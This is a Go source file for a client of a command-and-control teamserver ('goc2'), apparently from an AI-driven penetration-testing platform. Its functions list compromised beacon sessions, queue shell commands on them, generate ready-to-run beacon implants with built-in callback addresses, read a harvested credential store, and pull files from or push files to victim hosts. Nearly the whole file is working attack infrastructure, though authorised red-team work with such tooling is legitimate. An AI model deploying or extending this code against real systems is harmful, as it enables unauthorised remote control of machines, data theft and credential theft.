// Package c2client — a Go client for the goc2 teamserver admin API (ported from AI-PENTEST's
// backend/app/core/goc2.py). The C2 core is hosted by a separately running goc2-server (the
// /api/v1/c2/* contract); this package only speaks HTTP to it and does not port the server itself.
//
// Config comes from GOC2_URL (default http://172.25.0.1:18400, the compose gateway to the host's
// admin interface) and GOC2_TOKEN.
package c2client

import (
	"bytes"
	"context"
	"encoding/base64"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"os"
	"strings"
	"sync"
	"time"
)

// DefaultURL matches the Python side. DefaultToken was removed (2026-11-04 self-audit 1934):
// a static default token means every unconfigured deployment shares one credential. It is now
// fail-closed — GOC2_TOKEN or the platform's c2_token setting must be set explicitly, otherwise
// C2 calls return a clear error.
const (
	DefaultURL = "http://172.25.0.1:18400"
)

// Config holds the goc2 admin interface connection settings.
type Config struct {
	BaseURL string
	Token   string
}

// FromEnv builds a config from the environment (falling back to defaults).
func FromEnv() Config {
	u := strings.TrimSpace(os.Getenv("GOC2_URL"))
	if u == "" {
		u = DefaultURL
	}
	t := strings.TrimSpace(os.Getenv("GOC2_TOKEN")) // empty = not configured; the caller raises a clear error on an empty token
	return Config{BaseURL: strings.TrimRight(u, "/"), Token: t}
}

// ---- Global default config (the server overrides it from settings; precedence: settings > env > built-in default) ----

var (
	defaultMu       sync.RWMutex
	defaultCfg      Config
	defaultCfgValid bool
)

// SetDefault stores the runtime default, written at startup and on settings changes.
func SetDefault(cfg Config) {
	defaultMu.Lock()
	defaultCfg, defaultCfgValid = cfg, strings.TrimSpace(cfg.BaseURL) != ""
	defaultMu.Unlock()
}

// CurrentOrDefault is the effective config: settings override → env → built-in default.
func CurrentOrDefault() Config {
	defaultMu.RLock()
	defer defaultMu.RUnlock()
	if defaultCfgValid {
		return defaultCfg
	}
	return FromEnv()
}

// Client is a goc2 admin API client.
type Client struct {
	cfg Config
	hc  *http.Client
}

func New(cfg Config) *Client {
	if cfg.BaseURL == "" {
		cfg = CurrentOrDefault()
	}
	return &Client{cfg: cfg, hc: &http.Client{Timeout: 20 * time.Second}}
}

// ErrNotConfigured is returned when no goc2 access token is set. Callers use errors.Is to
// tell a configuration gap (fix it in Settings) apart from a genuine network failure, so the
// operator is not told "unreachable" when the real problem is a missing credential.
var ErrNotConfigured = errors.New("goc2 access token is not configured")

// Request is the generic call: it returns goc2's raw {"data":...} envelope. The error contract is
// {"detail": ...} plus an HTTP status code.
func (c *Client) Request(ctx context.Context, method, path string, params url.Values, jsonBody any) (map[string]any, error) {
	u := c.cfg.BaseURL + "/api/v1/c2" + path
	if len(params) > 0 {
		u += "?" + params.Encode()
	}
	var body io.Reader
	if jsonBody != nil {
		b, err := json.Marshal(jsonBody)
		if err != nil {
			return nil, err
		}
		body = bytes.NewReader(b)
	}
	if strings.TrimSpace(c.cfg.Token) == "" {
		return nil, fmt.Errorf("%w: set c2_token in the platform settings (or GOC2_TOKEN in the environment)", ErrNotConfigured)
	}
	req, err := http.NewRequestWithContext(ctx, method, u, body)
	if err != nil {
		return nil, err
	}
	req.Header.Set("Authorization", "Bearer "+c.cfg.Token)
	if jsonBody != nil {
		req.Header.Set("Content-Type", "application/json")
	}
	resp, err := c.hc.Do(req)
	if err != nil {
		return nil, fmt.Errorf("goc2 unreachable (%s): %w", c.cfg.BaseURL, err)
	}
	defer resp.Body.Close()
	raw, err := io.ReadAll(io.LimitReader(resp.Body, 64<<20)) // JSON for a DLL plus trailer reaches ~25MB (base64 inflation); 16MB truncates it and parsing fails
	if err != nil {
		return nil, err
	}
	var payload map[string]any
	if err := json.Unmarshal(raw, &payload); err != nil {
		return nil, fmt.Errorf("goc2 returned non-JSON (HTTP %d)", resp.StatusCode)
	}
	if resp.StatusCode >= 400 {
		detail, _ := payload["detail"].(string)
		if detail == "" {
			detail = fmt.Sprintf("goc2 HTTP %d", resp.StatusCode)
		}
		return payload, fmt.Errorf("%s", detail)
	}
	return payload, nil
}

// data extracts the data field from the {"data":...} envelope (returning the whole body when absent).
func unwrap(payload map[string]any) map[string]any {
	if d, ok := payload["data"].(map[string]any); ok {
		return d
	}
	return payload
}

// ClientSummary holds beacon session summary fields (the JSON passes goc2's response straight through).
type ClientSummary = map[string]any

// ListClients GET /clients — the beacon session list.
func (c *Client) ListClients(ctx context.Context, params url.Values) ([]any, error) {
	payload, err := c.Request(ctx, http.MethodGet, "/clients", params, nil)
	if err != nil {
		return nil, err
	}
	if arr, ok := payload["data"].([]any); ok {
		return arr, nil
	}
	if d, ok := unwrap(payload)["clients"].([]any); ok {
		return d, nil
	}
	return []any{}, nil
}

// GetClient GET /clients/{id} — one session's details.
func (c *Client) GetClient(ctx context.Context, sessionID string) (map[string]any, error) {
	payload, err := c.Request(ctx, http.MethodGet, "/clients/"+url.PathEscape(sessionID), nil, nil)
	if err != nil {
		return nil, err
	}
	return unwrap(payload), nil
}

// DeleteClient DELETE /clients/{id} — close a session.
func (c *Client) DeleteClient(ctx context.Context, sessionID string) error {
	_, err := c.Request(ctx, http.MethodDelete, "/clients/"+url.PathEscape(sessionID), nil, nil)
	return err
}

// EnqueueTask POST /clients/{id}/tasks — dispatch a task and return its task_id.
// Compatibility mapping: the exec task parameter command → the Go beacon's cmd (matching the Python side).
func (c *Client) EnqueueTask(ctx context.Context, clientID, taskType string, args map[string]any) (string, error) {
	if args == nil {
		args = map[string]any{}
	}
	if taskType == "exec" {
		if cmd, ok := args["command"]; ok {
			if _, has := args["cmd"]; !has {
				args["cmd"] = cmd
			}
			delete(args, "command")
		}
	}
	payload, err := c.Request(ctx, http.MethodPost, "/clients/"+url.PathEscape(clientID)+"/tasks", nil,
		map[string]any{"type": taskType, "args": args})
	if err != nil {
		return "", err
	}
	id, _ := unwrap(payload)["taskId"].(string)
	return id, nil
}

// ListTasks GET /clients/{id}/tasks — the task list (results included, polled to fetch output).
func (c *Client) ListTasks(ctx context.Context, sessionID string, params url.Values) ([]any, error) {
	payload, err := c.Request(ctx, http.MethodGet, "/clients/"+url.PathEscape(sessionID)+"/tasks", params, nil)
	if err != nil {
		return nil, err
	}
	if arr, ok := payload["data"].([]any); ok {
		return arr, nil
	}
	if d, ok := unwrap(payload)["tasks"].([]any); ok {
		return d, nil
	}
	return []any{}, nil
}

// ListListeners GET /listeners — the listener list.
func (c *Client) ListListeners(ctx context.Context) ([]any, error) {
	payload, err := c.Request(ctx, http.MethodGet, "/listeners", nil, nil)
	if err != nil {
		return nil, err
	}
	if arr, ok := payload["data"].([]any); ok {
		return arr, nil
	}
	if d, ok := unwrap(payload)["listeners"].([]any); ok {
		return d, nil
	}
	return []any{}, nil
}

// DeleteListener DELETE /listeners/{id}。
func (c *Client) DeleteListener(ctx context.Context, id string) error {
	_, err := c.Request(ctx, http.MethodDelete, "/listeners/"+url.PathEscape(id), nil, nil)
	return err
}

// GeneratePayload builds a directly deployable beacon binary (goc2 /api/v1/c2/generate).
// Connection parameters (server/listener/encoder) are compiled in — download and run, no command-line flags.
// Returns the binary plus metadata (filename/format/language/server/size/encoder).
func (c *Client) GeneratePayload(ctx context.Context, listenerID, format, server string) ([]byte, map[string]any, error) {
	body := map[string]any{
		"listener_id": listenerID,
		"format":      format,
	}
	if strings.TrimSpace(server) != "" {
		body["server"] = strings.TrimSpace(server) // callback address override (defaults to the request Host plus the listener port)
	}
	resp, err := c.Request(ctx, http.MethodPost, "/generate", nil, body)
	if err != nil {
		return nil, nil, err
	}
	b64, _ := resp["binary_b64"].(string)
	if b64 == "" {
		detail, _ := resp["detail"].(string)
		if detail == "" {
			detail = fmt.Sprintf("%v", resp)
		}
		return nil, nil, fmt.Errorf("goc2 returned no binary: %s", detail)
	}
	raw, err := base64.StdEncoding.DecodeString(b64)
	if err != nil {
		return nil, nil, fmt.Errorf("binary_b64 decode failed: %w", err)
	}
	meta := map[string]any{}
	for k, v := range resp {
		if k != "binary_b64" {
			meta[k] = v
		}
	}
	return raw, meta, nil
}

// ListCredentials GET /credentials — the credential store.
func (c *Client) ListCredentials(ctx context.Context) ([]any, error) {
	payload, err := c.Request(ctx, http.MethodGet, "/credentials", nil, nil)
	if err != nil {
		return nil, err
	}
	if arr, ok := payload["data"].([]any); ok {
		return arr, nil
	}
	if d, ok := unwrap(payload)["credentials"].([]any); ok {
		return d, nil
	}
	return []any{}, nil
}

// UpdateNotes PUT /clients/{id}/notes — a session note (the CS note).
func (c *Client) UpdateNotes(ctx context.Context, sessionID, notes string) error {
	_, err := c.Request(ctx, "PUT", "/clients/"+url.PathEscape(sessionID)+"/notes", nil,
		map[string]any{"notes": notes})
	return err
}

// ---- CS session feature wrappers (native task types) ----

// Download fetches a file: output is base64 of the file contents.
func (c *Client) Download(ctx context.Context, sessionID, path string) (string, error) {
	payload, err := c.Request(ctx, "POST", "/clients/"+url.PathEscape(sessionID)+"/tasks", nil,
		map[string]any{"type": "download", "args": map[string]any{"path": path}})
	if err != nil {
		return "", err
	}
	id, _ := unwrap(payload)["taskId"].(string)
	return id, nil
}

// Upload sends a file: data is base64 (goc2 names the field data, not content).
func (c *Client) Upload(ctx context.Context, sessionID, path, b64 string) (string, error) {
	payload, err := c.Request(ctx, "POST", "/clients/"+url.PathEscape(sessionID)+"/tasks", nil,
		map[string]any{"type": "upload", "args": map[string]any{"path": path, "data": b64}})
	if err != nil {
		return "", err
	}
	id, _ := unwrap(payload)["taskId"].(string)
	return id, nil
}

// Sleep adjusts the heartbeat interval.
func (c *Client) Sleep(ctx context.Context, sessionID string, interval float64, jitter float64) (string, error) {
	payload, err := c.Request(ctx, "POST", "/clients/"+url.PathEscape(sessionID)+"/tasks", nil,
		map[string]any{"type": "sleep", "args": map[string]any{"interval": interval, "jitter": jitter}})
	if err != nil {
		return "", err
	}
	id, _ := unwrap(payload)["taskId"].(string)
	return id, nil
}
